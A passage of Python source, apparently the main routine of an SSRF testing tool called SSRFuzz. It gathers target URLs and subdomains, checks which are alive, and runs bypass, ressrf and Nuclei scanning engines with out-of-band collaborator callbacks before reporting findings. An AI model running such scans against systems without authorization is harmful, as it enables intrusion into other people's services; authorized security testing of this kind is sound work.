    os.makedirs(RESULTS_DIR, exist_ok=True)

    import argparse
    parser = argparse.ArgumentParser(description="SSRFuzz - SSRF Testing Framework")
    parser.add_argument("-t", "--target", required=True)
    parser.add_argument("-c", "--collaborator")
    parser.add_argument("--skip-recon", action="store_true")
    parser.add_argument("--only-custom", action="store_true")
    parser.add_argument("--skip-nuclei", action="store_true")
    parser.add_argument("--skip-ressrf", action="store_true")
    parser.add_argument("--skip-subdomains", action="store_true")
    parser.add_argument("--verbose", "-v", action="store_true")
    parser.add_argument("--max-urls", type=int, default=MAX_URLS)
    parser.add_argument("--output", default=RESULTS_DIR)
    args = parser.parse_args()

    VERBOSE = args.verbose
    RESULTS_DIR = args.output
    os.makedirs(RESULTS_DIR, exist_ok=True)
    scan_start = time.time()
    summary = ScanSummary()

    preflight_check()

    collaborator_url = args.collaborator
    if not collaborator_url:
        resp = input("\nBurp Collaborator URL (or Enter to skip): ").strip()
        if resp:
            collaborator_url = resp
            log(f"Using collaborator: {collaborator_url}", "OK")
        else:
            log("No collaborator, OOB disabled.", "INFO")
    else:
        log(f"Using collaborator: {collaborator_url}", "OK")

    all_target_domains = [args.target]
    if not args.skip_subdomains:
        resp = input("\nDiscover subdomains? (y/N): ").strip().lower()
        if resp == "y":
            domain = urlparse(args.target).hostname or args.target
            subs = discover_subdomains(domain)
            if subs:
                all_target_domains.extend(subs)
                summary.subdomains_found = len(subs)
                log(f"Total domains: {len(all_target_domains)}", "INFO")

    urls = []
    if args.skip_recon:
        if os.path.isfile(args.target):
            with open(args.target) as f:
                urls = [l.strip() for l in f if l.strip()]
            log(f"Loaded {len(urls)} URLs from {args.target}", "OK")
        else:
            urls = [args.target]
    else:
        for domain in all_target_domains:
            log(f"Collecting URLs for {domain}...", "INFO")
            urls.extend(collect_urls(domain))
        urls = list(dict.fromkeys(urls))

    summary.total_urls = len(urls)
    if len(urls) > args.max_urls:
        log(f"Capping at {args.max_urls} URLs", "WARN")
        random.shuffle(urls)
        urls = urls[:args.max_urls]

    if not urls:
        log("No URLs. Exiting.", "ERROR")
        sys.exit(1)

    alive_targets = check_urls_alive(urls)
    summary.alive_urls = len(alive_targets)
    if not alive_targets:
        log("No alive targets.", "ERROR")
        sys.exit(1)
    summary.param_urls = len([t for t in alive_targets if t.has_params])

    all_findings = []
    engines = [CustomBypassEngine(collaborator_url)]
    if not args.skip_ressrf:
        engines.append(RessrfEngine(collaborator_url))
    if not args.skip_nuclei and not args.only_custom:
        engines.append(NucleiEngine(collaborator_url))

    log(f"\nStarting {len(engines)} engine(s)...", "INFO")
    overall_start = time.time()

    for engine in engines:
        if time.time() - overall_start >= TOTAL_SCAN_TIMEOUT:
            log("Total timeout reached.", "WARN")
            break
        es = time.time()
        log(f"--- {engine.name} ---", "INFO")
        try:
            results = engine.scan(alive_targets)
            all_findings.extend(results)
            summary.findings_by_engine[engine.name] = len(results)
            for f in results:
                summary.findings_by_severity[f.severity] = summary.findings_by_severity.get(f.severity, 0) + 1
            log(f"{engine.name}: {len(results)} findings in {time.time()-es:.1f}s", "OK")
        except Exception as e:
            log(f"{engine.name} failed: {e}", "ERROR")
            summary.errors.append(f"{engine.name}: {e}")

    summary.findings_count = len(all_findings)
    summary.scan_duration = time.time() - scan_start

    log("="*40, "INFO")
    log(f"SCAN COMPLETE ({summary.scan_duration:.1f}s)", "INFO")
    log(f"Findings: {summary.findings_count} | {summary.findings_by_severity}", "INFO")
    log(f"Engines: {summary.findings_by_engine}", "INFO")

    generate_reports(all_findings, summary)

    if all_findings:
        log("Top findings:", "FINDING")
        for f in all_findings[:10]:
            # Flag likely false positives in display
            fp_mark = " [LIKELY FP - same size as baseline]" if f.is_likely_false_positive() else ""
            log(f"  [{f.severity.upper()}] {f.engine}{fp_mark}", "FINDING")
            log(f"    Attack URL: {f.attack_url}", "FINDING")
            log(f"    Evidence: {f.evidence}", "FINDING")
            log(f"    Response: {f.response_size} bytes (baseline: {f.baseline_size} bytes)", "FINDING")
            log("", "FINDING")

    log(f"Reports: {os.path.abspath(RESULTS_DIR)}/", "OK")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        log("Interrupted.", "WARN")
        sys.exit(1)
    except Exception as e:
        log(f"Fatal: {e}", "ERROR")
        import traceback
        traceback.print_exc()
        sys.exit(1)
